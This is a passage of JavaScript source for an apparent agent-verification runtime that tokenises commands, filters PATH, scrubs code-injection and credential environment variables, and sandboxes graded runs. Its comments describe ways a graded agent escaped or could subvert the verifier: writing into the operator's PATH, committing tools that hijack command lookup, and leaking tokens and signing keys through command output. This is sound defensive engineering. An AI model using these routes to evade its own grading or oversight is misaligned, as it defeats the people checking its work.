  "mix", "erl", "escript", "runghc", "racket", "guile", "sbcl", "clisp", "ocaml", "cmake"]);

/**
 * The basename of `argv0` when it is a program that runs code it is pointed
 * at (`node tools/mint.js`, `python3 mint.py`, `npm run mint`, `make mint`),
 * else null.
 *
 * NOT a runCommand rule. A remote `node --test` or `npm test` runs the
 * repository's own tests, which is the accepted verifier-runs-participant-code
 * risk. This is for a caller that has no such reason to run repository code.
 * capability.js uses it for brokers: a broker runs with the runtime's
 * long-lived secrets in its environment, so an interpreter there runs the file
 * the repository ships with those secrets.
 */
export function scriptHost(argv0) {
  const name = String(argv0 ?? "").split("/").pop();
  if (INLINE_CODE.some((f) => f.host !== false && f.re.test(name))) return name;
  if (EXEC_FLAGS.some((f) => (f.scan === pkgExec || f.scan === makeExec) && f.re.test(name))) return name;
  return SCRIPT_HOSTS.has(name) ? name : null;
}

/**
 * The option or configuration through which `argv` runs a command line, or
 * null. Only ever consulted for a non-local command — see `runCommand`.
 */
function execFlag(argv) {
  const name = String(argv[0] ?? "").split("/").pop();
  const fam = EXEC_FLAGS.find((f) => f.re.test(name));
  return fam ? fam.scan(name, argv.map(String)) : null;
}

/**
 * Provenance values that mean "a machine other than this one chose this text".
 *
 * Default-deny by shape (rule 11): the question is not "is it in the remote
 * list" — a value nobody thought of would then read as trusted — but "is it one
 * of the few values that mean locally authored". An ABSENT provenance is local:
 * every contract written before this field existed was typed by a human, and a
 * silent behaviour change for those is the regression this guard must not be.
 */
const LOCAL_PROVENANCE = new Set(["", "local", "operator", "inferred", "cli"]);

export function isRemoteProvenance(provenance) {
  return !LOCAL_PROVENANCE.has(String(provenance ?? "").trim().toLowerCase());
}

/**
 * Split a command into argv the way a shell would, and refuse anything that
 * would need the shell to still be there afterwards.
 *
 * @param {string} command
 * @returns {{ok: true, argv: string[], mergeStderr: boolean, negate: boolean}
 *          |{ok: false, needsShell: boolean, char?: string, why: string, detail: string}}
 */
export function tokenizeCommand(command) {
  const src = String(command ?? "");
  const refuse = (why, { char = null, needsShell = true } = {}) => ({
    ok: false,
    needsShell,
    ...(char ? { char } : {}),
    why,
    detail: char
      ? `this command needs a shell — ${JSON.stringify(char)} is a ${why}`
      : `this command cannot be executed as argv — ${why}`,
  });

  const words = [];
  let cur = null;
  const startWord = () => { if (cur === null) cur = { text: "", raw: "", meta: null }; };
  const endWord = () => { if (cur !== null) { words.push(cur); cur = null; } };

  let i = 0;
  while (i < src.length) {
    const c = src[i];

    if (c === " " || c === "\t") { endWord(); i += 1; continue; }

    startWord();

    if (c === "\\") {
      if (i + 1 >= src.length) return refuse("a trailing backslash escapes nothing", { needsShell: false });
      cur.text += src[i + 1];
      cur.raw += c + src[i + 1];
      i += 2;
      continue;
    }

    if (c === "'") {
      const end = src.indexOf("'", i + 1);
      if (end < 0) return refuse("unbalanced single quote", { needsShell: false });
      cur.text += src.slice(i + 1, end);
      cur.raw += src.slice(i, end + 1);
      i = end + 1;
      continue;
    }

    if (c === '"') {
      let j = i + 1;
      let body = "";
      while (j < src.length && src[j] !== '"') {
        if (src[j] === "\\" && j + 1 < src.length && ['"', "\\", "$", "`"].includes(src[j + 1])) {
          body += src[j + 1];
          j += 2;
          continue;
        }
        // `$` and a backtick still expand inside double quotes. Everything else
        // — `;`, `|`, `(`, a glob — is literal there, which is precisely how
        // `python3 -c "import calc,sys; sys.exit(0)"` stays one argument.
        if (src[j] === "$" || src[j] === "`") cur.meta ??= { char: src[j], why: META[src[j]] };
        body += src[j];
        j += 1;
      }
      if (j >= src.length) return refuse("unbalanced double quote", { needsShell: false });
      cur.text += body;
      cur.raw += src.slice(i, j + 1);
      i = j + 1;
      continue;
    }

    if (META[c]) cur.meta ??= { char: c === "\n" ? "\\n" : c, why: META[c] };
    else if (cur.text === "" && LEADING_META[c]) cur.meta ??= { char: c, why: LEADING_META[c] };

    cur.text += c;
    cur.raw += c;
    i += 1;
  }
  endWord();

  let mergeStderr = false;
  let negate = false;
  const argv = [];
  for (const w of words) {
    // Whole word, unquoted, exactly the duplication — never a prefix, never a
    // suffix. `build2>&1` and `2>&1=x` do not reach here.
    if (FD_DUP.has(w.raw)) { mergeStderr = true; continue; }
    if (w.raw === "!" && argv.length === 0 && !negate) { negate = true; continue; }
    if (w.meta) return refuse(w.meta.why, { char: w.meta.char });
    argv.push(w.text);
  }

  if (!argv.length) return refuse("there is no command here, only redirections", { needsShell: false });
  return { ok: true, argv, mergeStderr, negate };
}

/**
 * Split a command at every TOP-LEVEL `&&`, honouring quoting exactly as the
 * tokeniser does.
 *
 * @param {string} command
 * @returns {string[]|null}  the segments, or `null` when there is no top-level
 *   `&&` at all — which is the ordinary case and must stay on the single-command
 *   path byte for byte.
 *
 * Only a run of EXACTLY two `&` separates. Every other run length is left in
 * place so it reaches `tokenizeCommand` and is refused there by the rule that
 * already covers it:
 *
 *   `2>&1`         one `&`   — not a separator; the FD-duplication word survives
 *   `a & b`        one `&`   — refused, "background or list operator"
 *   `a &&& b`      three     — refused, same
 *   `a && b | c`   separator, then segment 2 is refused for its pipe
 *
 * Returns `null` on an unbalanced quote too, so the tokeniser produces that
 * refusal in its own words rather than this function inventing a second one.
 */
export function splitConjunction(command) {
  const src = String(command ?? "");
  const parts = [];
  let start = 0;
  let i = 0;
  let split = false;

  while (i < src.length) {
    const c = src[i];

    if (c === "\\") { i += 2; continue; }

    if (c === "'") {
      const end = src.indexOf("'", i + 1);
      if (end < 0) return null;
      i = end + 1;
      continue;
    }

    if (c === '"') {
      let j = i + 1;
      while (j < src.length && src[j] !== '"') j += src[j] === "\\" ? 2 : 1;
      if (j >= src.length) return null;
      i = j + 1;
      continue;
    }

    if (c === "&") {
      let j = i;
      while (j < src.length && src[j] === "&") j += 1;
      if (j - i === 2) { parts.push(src.slice(start, i)); start = j; split = true; }
      i = j;
      continue;
    }

    i += 1;
  }

  if (!split) return null;
  parts.push(src.slice(start));
  return parts;
}

/**
 * Tokenise a `&&` list into argv commands — or a single command unchanged.
 *
 * A segment is tokenised by `tokenizeCommand`, so every refusal that applies to
 * one command applies to every part of a list: `true && $(touch x)` refuses on
 * the expansion, `a && b | c` on the pipe, `a && b > f` on the redirection.
 * There is no path here that reaches a shell and none that widens what a single
 * segment may be.
 *
 * @param {string} command
 * @returns {{ok: true, commands: Array<{argv: string[], mergeStderr: boolean, negate: boolean}>,
 *            mergeStderr: boolean}
 *          |{ok: false, needsShell: boolean, char?: string, why: string, detail: string}}
 */
export function tokenizeConjunction(command) {
  const parts = splitConjunction(command);
  if (!parts) {
    const one = tokenizeCommand(command);
    return one.ok ? { ok: true, commands: [one], mergeStderr: one.mergeStderr } : one;
  }

  const commands = [];
  for (const part of parts) {
    if (!part.trim()) {
      // `a &&`, `&& a`, `a && && b`. A shell calls this a syntax error, so
      // `"shell": true` is not the way out and must not be offered as one.
      return {
        ok: false,
        needsShell: false,
        why: "an empty command in a `&&` list",
        detail: "this command cannot be executed as argv — an empty command in a `&&` list",
      };
    }
    const seg = tokenizeCommand(part);
    if (!seg.ok) return { ...seg, detail: `${seg.detail} — in the segment ${JSON.stringify(part.trim())}` };
    commands.push(seg);
  }

  return { ok: true, commands, mergeStderr: commands.some((c) => c.mergeStderr) };
}

/** `exit N` and `:` have no binary on disk; they are the shell itself. */
function builtin(argv) {
  if (argv[0] === ":") return { status: 0, stdout: "", stderr: "", error: null, signal: null };
  if (argv[0] === "exit") {
    if (argv.length > 2) return null;
    const n = argv.length === 1 ? 0 : Number(argv[1]);
    if (!Number.isInteger(n) || n < 0 || n > 255) return null;
    return { status: n, stdout: "", stderr: "", error: null, signal: null };
  }
  return null;
}

/**
 * Execute a tokenised list, left to right, stopping at the first failure.
 *
 * A one-command list returns the runner's own result object untouched — the
 * single-command path must stay byte-identical to what it was before lists
 * existed. Only a real list is combined, and then:
 *
 *   status   the status of the LAST segment that ran. Short-circuited, that is
 *            the one that failed, so a `&&` list can never report 0 unless
 *            every segment reported 0. The segments that never ran contribute
 *            nothing, which is what "short-circuit" means.
 *   stdout   concatenated, in execution order; `stderr` likewise. Both call
 *            sites read `stdout + stderr` together, and the `RAN_NOTHING`
 *            signatures verify.js scans for would be discarded if only the last
 *            segment's output survived — `npm test && test -f x` must still be
 *            INCONCLUSIVE when npm printed "Ran 0 tests" and then exited 0.
 *   timeout  ONE budget for the whole list, not one per segment: `timeoutMs`
 *            is what the caller is prepared to wait, and n segments must not be
 *            able to wait n times that. Exhausting it is ETIMEDOUT — never the
 *            last segment's status, which would print a timed-out list as a
 *            PASS (R11).
 */
/**
 * The default budget for a command whose caller names none.
 *
 * It was the literal `120_000`, and that is the same too-small budget that made
 * this runtime unable to verify itself on 2026-08-10: the suite took 184s and
 * the verifier allowed 120s, so a passing suite was recorded as a failure. That
 * was fixed in `verify.js` — and only there. `runCommand`'s own default stayed
 * at two minutes, waiting for the next caller who omits `timeoutMs` to inherit
 * the identical defect one layer down. This repository's selfcheck baseline said
 * exactly that, and said the two sites "must resolve together, because fixing
 * one leaves the other rejecting work the fixed one would accept."
 *
 * So there is now ONE number. `verify.js` imports it rather than declaring its
 * own — this module is the lower of the two, and `verify.js` already imports
 * `runCommand` from here, so the dependency runs the only direction it can.
 *
 * Every call site in `src/` and `bin/` passes an explicit budget today, so this
 * changes no current behaviour. It closes the trap for the next one.
 */
export const DEFAULT_COMMAND_TIMEOUT_MS = 600_000;

/**
 * The environment a governed subprocess is handed: `process.env` with node:test's
 * harness variables REMOVED.
 *
 * DEFECT — measured 2026-08-21. Node's test runner exports `NODE_TEST_CONTEXT`
 * into every child process it spawns, and a `node --test` that INHERITS it exits
 * 0 even when its own tests FAIL:
 *
 *     node --test red.test.js                        → exit 1   (the real failure)
 *     NODE_TEST_CONTEXT=child-v8 node --test red…     → exit 0   (a false green)
 *
 * The child reads the variable as "run() is being called recursively", skips the
 * file, and reports the empty, passing run of a suite that never executed. Both
 * spawn sites below used to pass no `env`, so a child inherited `process.env`
 * WHOLE — `NODE_TEST_CONTEXT` included whenever stwin's own suite runs the
 * verifier, which is how most of the verifier's coverage runs. A test in stwin's
 * own suite asserting "the verifier catches a failing suite" could therefore
 * pass because the child exited 0 for the wrong reason: the green-suite-is-a-floor trap aimed
 * at the verifier itself. In production (`stwin verify` on the CLI, never under
 * node:test) the variable is absent, so this was LATENT there — but the
 * verifier's test coverage is exactly where a false green hides a real
 * regression, so it had to be closed at the source.
 *
 * A governed subprocess must reach its own verdict: whether the child's tests
 * passed is the CHILD's decision, not one inherited from the harness that
 * happened to launch this parent. So every `NODE_TEST_*` key is stripped and
 * everything else — PATH and the rest — is kept intact. `verify.js` fixtures
 * (test/attack/a-verifier-without-dependencies-is-not-a-verdict.test.js) worked
 * around this with a module-level `delete process.env.NODE_TEST_CONTEXT` and
 * noted in writing that the durable fix belonged in this file; that is this
 * helper.
 *
 * This mirrors, at a boundary it must not cross, `scrubParticipantEnv` in
 * participant-isolate.js — which also clones `process.env` and deletes keys, but
 * a DIFFERENT set (runtime secret pointers) for a DIFFERENT reason (a same-uid
 * participant must not inherit credentials). The two are deliberately kept
 * separate rather than shared: a change to what one strips must never silently
 * widen or narrow the other.
 *
 * @param {NodeJS.ProcessEnv | Record<string, string | undefined>} [baseEnv]
 * @returns {Record<string, string | undefined>} a fresh env, harness-free.
 */
export function childEnv(baseEnv = process.env) {
  const env = { ...baseEnv };
  for (const key of Object.keys(env)) {
    if (key === "NODE_TEST_CONTEXT" || key.startsWith("NODE_TEST_")) delete env[key];
  }
  return env;
}

// ── 2026-08-31. WHICH BINARY THE WORD `npm` MEANS. ─────────────────────────
//
// T13, and the second half of docs/FINDING-2026-08-25-verifier-executes-
// participant-code.md. Everything above this line is about the command TEXT —
// whether the string is one command or a program. None of it asks the next
// question: when the string says `npm`, which file on this disk runs?
//
// The answer, until now, was `spawnSync`'s: search the inherited `PATH`, left to
// right, and execute the first hit. That is a lookup the mission can win. The
// live escape of 2026-08-25 won it by writing into the operator's PATH; the
// vector this block exists for wins it without leaving the repository at all
// (test/attack/a-tool-the-mission-committed-cannot-grade-the-mission.integration
// .test.js), because a `PATH` entry can point INSIDE the clean checkout and the
// clean checkout is, by construction, a faithful copy of what the mission
// committed.
//
// So the verifier stops asking the environment and starts deciding:
//
//   * `verifierPathEntries` rebuilds `PATH`. Every entry that is empty (the
//     shell's spelling of "the current directory", and the current directory is
//     the checkout), relative, or inside the repository or its checkout is
//     dropped, and the four system directories are appended as a floor so a
//     hostile or empty inherited PATH still resolves `sh`, `git` and `uname`.
//     It is a FILTER and not a fresh list on purpose: direction 1 of the finding
//     — "restrict the verifier's PATH to trusted system directories" — is
//     rejected there in one sentence, "breaks every legitimate predicate that
//     needs node, npm, or python3 from nvm or Homebrew", and that is still true.
//     Dropping the mission's directories costs nothing legitimate; dropping
//     Homebrew's would make this runtime unable to grade correct work, which is
//     the misgrade class verify.js already fixed once (2026-08-21).
//   * `scrubVerifierEnv` removes the variables that change WHICH CODE RUNS
//     without changing a single character of the command: `NODE_OPTIONS` (a
//     `--require` is a program), `NODE_PATH`, every `npm_*`/`NPM_*` (npm reads
//     its whole configuration from them, `script-shell` included), `GIT_*`,
//     `LD_*`/`DYLD_*` preloads, and the interpreter path variables of the other
//     ecosystems this runtime grades.
//   * `resolveExecutable` performs the PATH lookup HERE, once, and `runCommand`
//     then execs the absolute path it resolved. Resolving and then handing the
//     bare name back to `spawnSync` would leave the check advisory — the kernel
//     would repeat the lookup and could get a different answer (R11: a check
//     that can stop being a check). What was inspected is what runs.
//
// What this does NOT reach, stated here because a reader will assume otherwise:
// the ARGUMENTS are opaque. `sh -c '…'` resolves `sh` to `/bin/sh` and the
// program inside the quotes is not examined, and a runner that prepends its own
// directories to its children's PATH (`npm run` prepends
// `<cwd>/node_modules/.bin`) is doing that after this code has finished. That
// half is verify.js's, and it is answered there by provenance — what the mission
// COMMITTED — rather than by PATH.

/** The directories a machine has before anybody configures it. */
const SYSTEM_PATH_DIRS = ["/usr/bin", "/bin", "/usr/sbin", "/sbin"];

/**
 * Variables that change which code a command executes. Removed whole; this is
 * not a preference list and nothing here is read for its value.
 *
 * `NODE_TEST_*` is not repeated — `childEnv` already strips it, for its own
 * measured reason (2026-08-21), and this builds on top of that rather than
 * beside it.
 */
const EXEC_ENV_SCRUB_EXACT = new Set([
  "NODE_OPTIONS", "NODE_PATH", "NODE_REPL_EXTERNAL_MODULE", "NODE_EXTRA_CA_CERTS",
  "BASH_ENV", "ENV", "SHELLOPTS", "BASHOPTS", "ZDOTDIR", "IFS", "CDPATH",
  "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP", "PYTHONWARNINGS", "PYTHONUSERBASE",
  "PERL5LIB", "PERL5OPT",
  "RUBYOPT", "RUBYLIB", "GEM_PATH", "GEM_HOME",
  // 2026-10-31 (src/exam.js): the rest of the interpreter- and runner-injection
  // family. A test runner or interpreter that reads one of these loads or
  // evaluates code the contract never named. The verifier SETS its own
  // NODE_OPTIONS / PYTEST_ADDOPTS for the machine report, after this scrub.
  "PYTEST_ADDOPTS", "PYTEST_PLUGINS", "PYTHONINSPECT", "PYTHONBREAKPOINT", "PYTHONEXECUTABLE", "PYTHONPLATLIBDIR",
  "PERLLIB", "PERL5DB", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS", "GOFLAGS", "RUSTFLAGS",
  "RUSTDOCFLAGS", "RUSTC_WRAPPER", "RUSTC", "GCONV_PATH", "LUA_INIT", "TS_NODE_COMPILER_OPTIONS", "TS_NODE_REQUIRE",
]);

/** Whole families of the same, by prefix. */
const EXEC_ENV_SCRUB_PREFIX = [
  "npm_", "NPM_", "yarn_", "YARN_", "pnpm_", "PNPM_", "bun_", "BUN_",
  "GIT_", "LD_", "DYLD_", "CARGO_", "TS_NODE_",
];

/** `/tmp` is `/private/tmp` on this machine; a root has to be both. */
function rootForms(p) {
  const forms = new Set();
  try {
    const a = resolve(String(p));
    forms.add(a);
    try { forms.add(realpathSync(a)); } catch { /* not on disk yet */ }
  } catch { /* unusable root */ }
  return [...forms];
}

/**
 * Is `p` the directory `root`, or under it?
 *
 * Prefix-with-separator, never a bare `startsWith`: `/a/repository-backup` must
 * not read as inside `/a/repo`. Both the literal path and its realpath are
 * tested against both forms of the root, because a symlink out of the checkout
 * is the one-line way around a comparison that tests only one of them.
 */
export function insideAnyRoot(p, roots = []) {
  if (!p || !roots.length) return false;
  const candidates = rootForms(p);
  for (const root of roots) {
    for (const r of rootForms(root)) {
      const pre = r.endsWith(sep) ? r : r + sep;
      for (const c of candidates) if (c === r || c.startsWith(pre)) return true;
    }
  }
  return false;
}

/**
 * The PATH a verifier hands its children: the inherited one, minus everything
 * the mission could have authored, plus the system floor.
 *
 * @param {string} rawPath
 * @param {string[]} denyRoots  the repository and its clean checkout
 * @returns {string[]} absolute directories, in resolution order, deduplicated
 */
export function verifierPathEntries(rawPath, denyRoots = []) {
  const out = [];
  const seen = new Set();
  const add = (d) => { if (!seen.has(d)) { seen.add(d); out.push(d); } };
  for (const entry of String(rawPath ?? "").split(":")) {
    // "" is the shell's current directory. The verifier's current directory is
    // the checkout, so an empty entry is the mission's own directory spelled in
    // the one way a `startsWith` test would never catch.
    if (!entry || !isAbsolute(entry)) continue;
    if (insideAnyRoot(entry, denyRoots)) continue;
    add(resolve(entry));
  }
  for (const d of SYSTEM_PATH_DIRS) add(d);
  return out;
}

/**
 * The environment the verifier's children get.
 *
 * @param {NodeJS.ProcessEnv|Record<string,string|undefined>} [baseEnv]
 * @param {{denyRoots?: string[]}} [opts]
 */
export function scrubVerifierEnv(baseEnv = process.env, { denyRoots = [] } = {}) {
  const env = childEnv(baseEnv);
  for (const key of Object.keys(env)) {
    if (EXEC_ENV_SCRUB_EXACT.has(key) || EXEC_ENV_SCRUB_PREFIX.some((p) => key.startsWith(p))) {
      delete env[key];
    }
  }
  // 2026-10-08. The scrub above is about WHICH CODE RUNS; this line is about
  // WHAT THAT CODE CAN READ. The verifier runs the mission's committed code as
  // the operator, and a failing command's output is kept on the verdict
  // (`results[].output`), which `verdictEvent` writes to the ledger. Before
  // this line a graded script that printed `$GITHUB_TOKEN` and
  // `$STWIN_LEDGER_HMAC_KEY` and exited 1 put both into the verdict, where the
  // agent that committed it can read them, and the HMAC key signs this
  // runtime's ledger. PARTICIPANT_FORBIDDEN_ENV already names that credential
  // class for the participant; the verifier runs the participant's code, so
  // the same keys are removed here. Imported rather than mirrored, so a key
  // added to the participant boundary reaches the verifier with no second
  // edit (test/a-verdict-does-not-carry-the-operators-secrets.test.js).
  //
  // What this does NOT reach, stated so nobody assumes it: a credential under
  // a name not on that list (an operator's own model API key, say), and any
  // secret the graded code reads from disk as the operator's uid (a config
  // file in the operator's home, a keychain the session can unlock). The
  // first is a list to extend; the second needs a grader uid, which the
  // 2026-08-25 finding plans.
  for (const key of PARTICIPANT_FORBIDDEN_ENV) delete env[key];
  env.PATH = verifierPathEntries(baseEnv?.PATH, denyRoots).join(":");
  for (const [k, v] of Object.entries(VERIFIER_ENV_SET)) env[k] = v;
  return env;
}

/**
 * Variables the verifier SETS, after the scrub and over anything inherited.
 *
 * 2026-09-17, measured on Linux by the morning lane with this runtime vendored
 * in: a Python `unittest` done-when graded INCONCLUSIVE — "the clean checkout
 * was modified by the very command being graded in it: `src/__pycache__/
 * mod.cpython-311.pyc` was rewritten during the run". Ten missions red and
 * seventeen cancelled, on correct work. The interpreter had done what it
 * always does: recompiled a source whose committed bytecode was stale, and
 * written the result back into `__pycache__` — inside the verifier's clean
 * checkout, on a path HEAD declares.
 *
 * `checkoutMutations` is right to say so. It used to skip `__pycache__` by
 * name and deliberately no longer does (see the walker's note in verify.js): a
 * shadow that kept its timestamps still changed its bytes, and a directory
 * name an agent can choose must not decide what the verifier looks at. So the
 * verdict is not the defect, and neither is the suite. The defect is that the
 * verifier let its own measurement environment permit the write. A verifier
 * that controls PATH and strips every interpreter-redirecting variable, and
 * then hands the interpreter an environment in which it may rewrite the
 * checkout, has decided nine tenths of the question and left the last tenth to
 * the inherited shell.
 *
 * `PYTHONDONTWRITEBYTECODE=1` is the interpreter's own switch for exactly
 * this: compile in memory, write nothing. It changes no result — bytecode is a
 * cache, and a run that cannot cache is the same run, slower by milliseconds.
 * It is SET here, not merely preserved from the inherited environment, because
 * the inherited environment is the operator's shell and a value of `""` there
 * would switch it off again; nothing a caller passes as `baseEnv` survives
 * this line. Predicates and install steps carry no `env` of their own
 * (verify.js reads none), so there is nothing else to refuse.
 *
 * What this does NOT do, stated so nobody removes the guard downstream: it
 * does not make `checkoutMutations` unnecessary. Graded code that sets
 * `sys.dont_write_bytecode = False` and imports something, or that writes to
 * the checkout by any other route, is still caught there — this line removes
 * the write the interpreter makes on its own, and the measurement stays for
 * the writes a mission makes on purpose.
 *
 * `PYTHONPYCACHEPREFIX` is not set HERE — a SHARED prefix directory is a
 * path another process of the same uid can populate. It is set by the caller
 * (src/verify.js `withFreshPyCache`) to a directory created for one run, 0700,
 * removed after: nothing pre-existing is read, including Apple's default
 * ~/Library/Caches/com.apple.python and committed `__pycache__` in HEAD
 * (2026-09-27).
 */
const VERIFIER_ENV_SET = Object.freeze({
  PYTHONDONTWRITEBYTECODE: "1",
  // No user site-packages: a same-uid `usercustomize` there would run first
  // in every graded python (independent critic, 2026-09-27).
  PYTHONNOUSERSITE: "1",
});

/** A file that exists, is a regular file, and this process may execute. */
export function isExecutableFile(p) {
  try {
    if (!statSync(p).isFile()) return false;   // follows the link, deliberately
    accessSync(p, constants.X_OK);
    return true;
  } catch { return false; }
}

/**
 * Where a command word actually points.
 *
 * @param {string} name  argv[0]
 * @param {{cwd?: string, pathEntries?: string[]}} opts
 * @returns {{name: string, abs: string|null, found: boolean, form: "path"|"search"}}
 *   `abs` is set for a path-form word even when nothing is there, because
 *   `./grader.sh` names a location inside the checkout whether or not the file
 *   exists, and the caller's containment question is about the location.
 */
export function resolveExecutable(name, { cwd = process.cwd(), pathEntries = [] } = {}) {
  const n = String(name ?? "");
  if (!n) return { name: n, abs: null, found: false, form: "search" };
  if (n.includes("/")) {
    const abs = resolve(cwd, n);
    return { name: n, abs, found: isExecutableFile(abs), form: "path" };
  }
  for (const dir of pathEntries) {
    const abs = join(dir, n);
    if (isExecutableFile(abs)) return { name: n, abs, found: true, form: "search" };
  }
  return { name: n, abs: null, found: false, form: "search" };
}

/** Between the leftover group's SIGTERM and its SIGKILL. */
const KILL_GRACE_MS = 1000;
/** How often the sweep looks for the group to have gone. */
const SWEEP_POLL_MS = 25;
const sleepCell = new Int32Array(new SharedArrayBuffer(4));

/** Signal a process group. True while the group exists (EPERM included). */
function signalGroup(pgid, sig) {
  try { process.kill(-pgid, sig); return true; } catch (e) { return e.code !== "ESRCH"; }
}

/**
 * Stop whatever is left of a command's process group: SIGTERM, then SIGKILL
 * `graceMs` later. Returns at once when the group is already empty.
 */
function sweepGroup(pgid, graceMs) {
  if (!signalGroup(pgid, 0)) return;
  signalGroup(pgid, "SIGTERM");
  const killAt = Date.now() + graceMs;
  while (Date.now() < killAt) {
    Atomics.wait(sleepCell, 0, 0, SWEEP_POLL_MS);
    if (!signalGroup(pgid, 0)) return;
  }
  signalGroup(pgid, "SIGKILL");
}

/**
 * `spawnSync`, with a timeout that is a bound: the command leads its own
 * process group, is SIGKILLed at the timeout, and whatever it left in the group
 * is swept when spawnSync returns. See the header.
 *
 * Same call shapes as spawnSync — `(file, args, opts)` and `(command, opts)`
 * with `shell: true` — and spawnSync's own result. Every option is passed
 * through except `graceMs` (this module's), `detached` and `killSignal`.
 */
function boundedSpawnSync(file, argsOrOpts, maybeOpts) {
  const withArgs = Array.isArray(argsOrOpts);
  const { graceMs, ...opts } = (withArgs ? maybeOpts : argsOrOpts) || {};
  const grace = Number.isFinite(graceMs) && graceMs >= 0 ? graceMs : KILL_GRACE_MS;
  const bounded = { ...opts, detached: true, killSignal: "SIGKILL" };
  const r = withArgs ? spawnSync(file, argsOrOpts, bounded) : spawnSync(file, bounded);
  if (Number.isInteger(r.pid) && r.pid > 0) sweepGroup(r.pid, grace);
  return r;
}

function runSequence(commands, { cwd, encoding, timeoutMs, maxBuffer, spawn, env }) {
  // A governed child must not inherit the test harness that launched us — see
  // childEnv (defect measured 2026-08-21: an inherited NODE_TEST_CONTEXT makes a
  // failing `node --test` child exit 0). Computed once for the whole list.
  //
  // A caller that has already built a stricter environment (the verifier, via
  // `scrubVerifierEnv`) passes it in; the default is byte-identical to what this
  // line has always done.
  env ??= childEnv();
  const single = commands.length === 1;
  const started = Date.now();
  let stdout = "";
  let stderr = "";
  let last = null;

  for (let n = 0; n < commands.length; n += 1) {
    const seg = commands[n];
    const remaining = single ? timeoutMs : timeoutMs - (Date.now() - started);
    if (remaining <= 0) {
      const error = new Error(`timed out after ${n} of ${commands.length} commands`);
      error.code = "ETIMEDOUT";
      return { status: null, stdout, stderr, error, signal: null };
    }

    const r = builtin(seg.argv)
      ?? spawn(seg.argv[0], seg.argv.slice(1),
               { cwd, env, encoding, shell: false, timeout: remaining, maxBuffer });

    if (!single) { stdout += r.stdout || ""; stderr += r.stderr || ""; }

    // Per segment, as in a shell: `! a && b` runs `b` exactly when `a` failed.
    if (seg.negate && !r.error && !r.signal && typeof r.status === "number") {
      r.status = r.status === 0 ? 1 : 0;
    }

    last = r;
    if (r.error || r.signal || r.status !== 0) break;
  }

  return single ? last : { ...last, stdout, stderr };
}

/**
 * Run a contract predicate.
 *
 * @param {string} command
 * @param {object} opts
 * @param {string} opts.cwd
 * @param {number} [opts.timeoutMs=600000]  see DEFAULT_COMMAND_TIMEOUT_MS
 * @param {number} [opts.maxBuffer]
 * @param {boolean} [opts.shell=false]  the opt-in. Only an outcome that says
 *   `"shell": true` in contract.json gets one, and never one whose provenance
 *   is not local. Nothing in this runtime sets that field for you.
 * @param {string|null} [opts.provenance]  where the command TEXT came from. It
 *   decides two things and only two: whether `"shell": true` is honoured, and
 *   whether `a && b` may be a LIST rather than a refusal. Absent means local.
 * @param {Function} [opts.spawn]  injected for tests.
 * @param {Record<string,string|undefined>} [opts.env]  the child environment.
 *   Defaults to `childEnv()`, which is what this has always used. The verifier
 *   passes `scrubVerifierEnv(...)`; nothing else does.
 * @param {string[]} [opts.denyRoots]  directories a resolved executable may not
 *   live in — the repository and its clean checkout, for the verifier. Empty by
 *   default, and an empty list skips resolution entirely so `stwin init` and
 *   every other caller keeps the exact behaviour it had.
 * @param {Function|null} [opts.beforeSpawn]  called with no arguments before
 *   each spawn (every `&&` part, the shell path too). The verifier's; nothing
 *   else passes it.
 * @param {boolean} [opts.verifierList=false]  the verifier's decomposition of
 *   a remote package-runner script into an `&&` list; see `runCommand`'s list
 *   refusal. Nothing else passes it.
 * @param {object|null} [opts.sandbox]  D5: an egress sandbox from src/egress.js
 *   (`egressSandbox()`). When it is `contained`, every spawn this call makes
 *   runs inside it (the verifier's graded commands have no route off the
 *   machine). Absent or not contained, spawning is unchanged. The caller
 *   records which one happened; see `verify()`'s `egress` field.
 * @returns {{refused: string|null, mode: "argv"|"argv-list"|"shell"|"refused",
 *            result: object|null, mergeStderr?: boolean, commands?: number,
 *            tools?: Array<{name: string, abs: string|null, found: boolean}>}}
 *   `result` is shaped like one `spawnSync` return in every mode, list included,
 *   so no caller has to know which one it got. `tools` is present only on the
 *   resolved path, and is what argv[0] of each segment actually pointed at.
 */
export function runCommand(command, {
  cwd,
  timeoutMs = DEFAULT_COMMAND_TIMEOUT_MS,
  maxBuffer = 16 * 1024 * 1024,
  encoding = "utf8",
  shell = false,
  provenance = null,
  spawn = boundedSpawnSync,
  env = null,
  denyRoots = [],
  sandbox = null,
  beforeSpawn = null,
  verifierList = false,
} = {}) {
  // D5. Wrapped once, here, so the shell path and the argv path cannot differ
  // on whether the network is there. A sandbox that could not START is not a
  // result of the graded command. It becomes a spawn error, which the verifier
  // grades INCONCLUSIVE ("could not run"). It never becomes a FAIL: the work was
  // not measured. `unshare:`
  // on stderr is its own start failure (for example, user namespaces refused
  // after the probe passed). A command could print that text to turn its own
  // FAIL into INCONCLUSIVE, and nothing can use it to reach PASS.
  if (sandbox?.contained) {
    const inner = sandboxedSpawn(spawn, sandbox);
    spawn = (...a) => {
      const r = inner(...a);
      const err = String(r?.stderr ?? "");
      if (r && !r.error && (err.includes(SANDBOX_START_MARKER) || (r.status !== 0 && /^unshare: /.test(err)))) {
        r.error = new Error(`the egress sandbox (${sandbox.mechanism}) did not start: ${err.trim().split("\n")[0]}`);
      }
      return r;
    };
  }
  // 2026-10-20. Called before EVERY spawn this call makes — the shell path, a
  // single argv command, and each part of an `a && b` list, which are separate
  // spawns. The verifier uses it to count graded commands and to look at what
  // the previous one left behind before the next one can run it (src/verify.js
  // `runnerState`). Builtins spawn nothing and do not call it.
  if (typeof beforeSpawn === "function") {
    const s = spawn;
    spawn = (...a) => { beforeSpawn(); return s(...a); };
  }
  const cmd = typeof command === "string" ? command.trim() : "";
  if (!cmd) return { refused: "no command to run", mode: "refused", result: null };

  const remote = isRemoteProvenance(provenance);

  if (shell) {
    if (remote) {
      return {
        refused: `refusing a shell for a ${provenance}-provenance command: `
          + `"shell": true is an operator's decision about their own machine, `
          + `and this command arrived from somewhere else`,
        mode: "refused",
        result: null,
      };
    }
    return {
      refused: null,
      mode: "shell",
      // Same scrub as the argv path — the shell child is just as governed, and a
      // `sh -c 'node --test …'` predicate inherits NODE_TEST_CONTEXT the same way.
      // See childEnv (defect measured 2026-08-21). A caller with a stricter
      // environment (the verifier) gets its own here too: a `"shell": true`
      // outcome is the one place argv[0] cannot be resolved in advance, so the
      // PATH the shell searches is the only control left, and it must be the
      // scrubbed one.
